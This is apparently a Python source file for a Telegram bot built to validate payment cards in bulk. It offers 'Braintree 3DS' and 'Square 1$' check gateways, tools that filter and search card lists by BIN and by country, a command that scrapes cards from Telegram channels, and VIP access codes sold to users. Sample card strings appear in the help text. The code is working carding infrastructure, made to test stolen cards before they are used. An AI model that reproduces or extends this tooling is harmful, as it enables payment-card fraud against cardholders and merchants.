@bot.callback_query_handler(func=lambda call: call.data == "auth_panel")
async def auth_panel_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    text = premium_emoji(
        "🔐 <b>AUTH GATEWAYS</b>\n\n"
        "💳 <b>Braintree 3DS</b>\n"
        "To check a card, type: <code>/vbv [card]</code>\n\n"
        "Example:\n"
        "<code>/vbv 4111111111111111|12|25|123</code>"
    )
    back = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(back))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "tools_panel")
async def tools_panel_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    text = premium_emoji(
        "🔧 <b>TOOLS PANEL</b>\n\n"
        "🧹 <code>/clean</code> — Filter expired & duplicates\n"
        "📁 <code>/split [parts]</code> — Split file into parts\n"
        "🔍 <code>/bin [prefix]</code> — Search cards by prefix\n"
        "🌐 <code>/fl</code> — Extract cards by country\n"
        "📥 <code>/scr [link] [amount]</code> — Scrape from Telegram channel\n"
    )
    back = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(back))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "my_account")
async def my_account_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    un = call.from_user.username or "No Username"
    us = get_user_status(call.from_user.id)
    text = premium_emoji(f"👤 MY ACCOUNT:\n🆔 ID: <code>{call.from_user.id}</code>\n👤 Username: @{un}\n💎 Status: {us}")
    back = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(back))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "back_start")
async def back_start_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    un = call.from_user.username or "No Username"
    text = premium_emoji(f"⚡ Welcome! @{un} ⚡\n- - - - - - - - - - - - - - - -\n🚀 Bot Status: Online")
    try:
        await bot.edit_message_caption(caption=text, chat_id=call.message.chat.id, message_id=call.message.message_id, reply_markup=kb(_main_menu_rows()))
    except Exception:
        try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(_main_menu_rows()))
        except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "vip_cmds")
async def vip_cmds_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    text = premium_emoji(
        "💎 PLANS:\n\n"
        "🚧 Pricing not opened yet\n\n"
        "🤖 <b>FREE COMMANDS:</b>\n"
        "• /start\n• /vbv [card]\n"
        "• /sq [card]\n• /clean\n• /split [parts]\n• /bin [prefix]\n• /fl\n"
        "• /scr [link] [amount] — up to 10k\n• /stop\n• /code [key]"
    )
    back = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(back))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "check_panel")
async def check_panel_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    text = premium_emoji("💳 Choose check type:")
    rows = [
        [{"text": "Square 1$", "callback_data": "check_square", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}],
        [{"text": "Back", "callback_data": "back_start", "style": "danger"}],
    ]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(rows))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "check_square")
async def check_square_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    try: await bot.edit_message_text(premium_emoji("🧪 To check a card, type:\n<code>/sq [card]</code>\n\nExample:\n<code>/sq 5405344138117744|05|2027|775</code>"), call.message.chat.id, call.message.message_id)
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data.startswith("stop_mass_"))
async def stop_mass_callback(call):
    try: await bot.answer_callback_query(call.id, "🛑 Stopping...")
    except Exception: pass
    try:
        uid = int(call.data.split("_")[2])
        stop_users[uid] = True
    except Exception: pass

# ==================== File Upload & Gateway Callback ====================
def can_user_check(uid, mode="file"):
    if uid in ADMINS: return True
    if is_banned(uid): return False
    if uid in VIP_USERS and VIP_USERS[uid] > time.time(): return True
    return mode == "single"

@bot.message_handler(content_types=['document'])
async def handle_file_panel(message):
    if banned_guard(message): return
    uid = message.from_user.id
    chat_id = message.chat.id
    ALL_USERS.add(uid)
    if not can_user_check(uid, "file"):
        await bot.reply_to(message, premium_emoji("❌ This feature is only for VIP subscribers.")); return
    try:
        fp = await _download_doc(message)
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        count = 0
        for line in lines: count += len(extract_cards_from_text(line))
        if uid not in ADMINS and uid in VIP_USERS and VIP_USERS[uid] > time.time():
            if count > VIP_FILE_LIMIT:
                await bot.reply_to(message, premium_emoji(f"❌ Max {VIP_FILE_LIMIT} cards for VIP!\n📊 Your file: {count}"))
                try: os.remove(fp)
                except Exception: pass
                return
        pending_files[uid] = {"file_path": fp, "chat_id": chat_id, "ts": time.time()}
        rows = [
            [{"text": "Braintree 3DS", "callback_data": "gateway_braintree", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}],
            [{"text": "Square 1$", "callback_data": "gateway_square", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}],
        ]
        await bot.reply_to(message, premium_emoji(f"📁 File Received!\n💳 Cards: {count}\n\nChoose gateway:"), reply_markup=kb(rows))
    except Exception as e:
        await bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@bot.callback_query_handler(func=lambda call: call.data.startswith("gateway_"))
async def gateway_callback(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    uid = call.from_user.id
    gtype = call.data.split("_")[1]
    if uid not in pending_files:
        try: await bot.edit_message_text(premium_emoji("❌ File expired."), call.message.chat.id, call.message.message_id)
        except Exception: pass
        return
    if not can_user_check(uid, "file"):
        try: await bot.edit_message_text(premium_emoji("❌ This feature is only for VIP subscribers."), call.message.chat.id, call.message.message_id)
        except Exception: pass
        return
    un = call.from_user.username or call.from_user.first_name or "Unknown"
    fp = pending_files[uid]["file_path"]
    chat_id = pending_files[uid]["chat_id"]
    try: await bot.edit_message_text(premium_emoji(f"✅ {gtype.upper()} selected! Processing..."), call.message.chat.id, call.message.message_id)
    except Exception: pass
    gm = {"braintree": "Braintree 3DS", "square": "Square 1$"}
    gname = gm.get(gtype, "Unknown")
    try:
        if gtype == "braintree": await process_braintree_file(fp, chat_id, gname, un)
        elif gtype == "square": await process_square_file(fp, chat_id, gname, un)
    except Exception as e:
        try: await bot.send_message(chat_id, premium_emoji(f"❌ Processing error: {e}"))
        except Exception: pass
    pending_files.pop(uid, None)

# ==================== Admin ====================
def _is_admin(msg): return msg.from_user.id in ADMINS

@bot.message_handler(commands=['set_session'])
async def set_session_cmd(message):
    if not _is_admin(message): return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/set_session [string]</code>")); return
    s = parts[1].strip()
    try: StringSession(s)
    except Exception as e:
        await bot.reply_to(message, premium_emoji(f"❌ Invalid session: {e}")); return
    msg = await bot.reply_to(message, premium_emoji("🔄 Saving and reconnecting..."))
    try:
        ok = await reload_telethon(s)
        if ok: await bot.edit_message_text(premium_emoji("✅ Session saved. Telethon is now live."), message.chat.id, msg.message_id)
        else: await bot.edit_message_text(premium_emoji("⚠️ Session saved but Telethon failed to connect."), message.chat.id, msg.message_id)
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.message_handler(commands=['set_square'])
async def set_square_cmd(message):
    if not _is_admin(message): return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/set_square [url]</code>")); return
    url = parts[1].strip()
    if not url.startswith("http"):
        await bot.reply_to(message, premium_emoji("❌ Must be a URL.")); return
    _save_square_url(url)
    await bot.reply_to(message, premium_emoji(f"✅ Square URL saved:\n<code>{url}</code>"))

@bot.message_handler(commands=['show_square'])
async def show_square_cmd(message):
    if not _is_admin(message): return
    url = _load_square_url()
    await bot.reply_to(message, premium_emoji(f"🧪 Current Square URL:\n<code>{url}</code>"))

@bot.message_handler(commands=['ban_user'])
async def ban_user(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args: return
    try:
        target = int(args[0])
        if target == message.from_user.id: return
        add_ban(target)
        await bot.reply_to(message, premium_emoji(f"✅ User <code>{target}</code> banned."))
        try: await bot.send_message(target, premium_emoji("⛔ You can no longer use the bot."))
        except Exception: pass
    except Exception: pass

@bot.message_handler(commands=['unban_user'])
async def unban_user(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args: return
    try:
        target = int(args[0])
        if not is_banned(target): return
        remove_ban(target)
        await bot.reply_to(message, premium_emoji(f"✅ User <code>{target}</code> unbanned."))
        try: await bot.send_message(target, premium_emoji("✅ You have been unbanned."))
        except Exception: pass
    except Exception: pass

@bot.message_handler(commands=['prm'])
async def add_prm(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if len(args) < 2: return
    try:
        VIP_USERS[int(args[0])] = int(time.time()) + (int(args[1]) * 86400)
        await bot.reply_to(message, premium_emoji("✅ VIP added."))
    except Exception: pass

@bot.message_handler(commands=['rmprm'])
async def remove_prm(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args: return
    try:
        VIP_USERS.pop(int(args[0]), None)
        await bot.reply_to(message, premium_emoji("✅ VIP removed."))
    except Exception: pass

@bot.message_handler(commands=['wafa'])
async def wafa_command(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if len(args) < 2: return
    try:
        duration, max_users = int(args[0]), int(args[1])
        code = "WAFA-" + "-".join("".join(random.choices(string.ascii_uppercase + string.digits, k=4)) for _ in range(3))
        CODES[code] = {"duration": duration, "max_users": max_users, "used": 0, "created": time.time()}
        await bot.reply_to(message, premium_emoji(f"💰 Code: <code>{code}</code>"))
    except Exception: pass

@bot.message_handler(commands=['code'])
async def code_command(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if not args: return
    code = args[0].upper()
    if code not in CODES: return
    cd = CODES[code]
    if cd["used"] >= cd["max_users"]: return
    VIP_USERS[message.from_user.id] = int(time.time()) + cd["duration"] * 86400
    cd["used"] += 1
    await bot.reply_to(message, premium_emoji(f"🚀 VIP activated for {cd['duration']} days."))

# ==================== Cleanup ====================
async def cleanup_task():
    while True:
        await asyncio.sleep(300)
        now = time.time()
        for uid, e in list(pending_files.items()):
            if now - e.get("ts", 0) > 1800:
                try: os.remove(e["file_path"])
                except Exception: pass
                pending_files.pop(uid, None)
        for k, e in list(FL_STORAGE.items()):
            try:
                ts = int(k.split("_")[1])
                if now - ts > 3600:
                    try: os.remove(e["fp"])
                    except Exception: pass
                    FL_STORAGE.pop(k, None)
            except Exception: pass

# ==================== Main ====================
async def main():
    await init_telethon()
    asyncio.create_task(cleanup_task())
    print("🚀 Bot Started!")
    await bot.infinity_polling()

if __name__ == "__main__":
    asyncio.run(main())
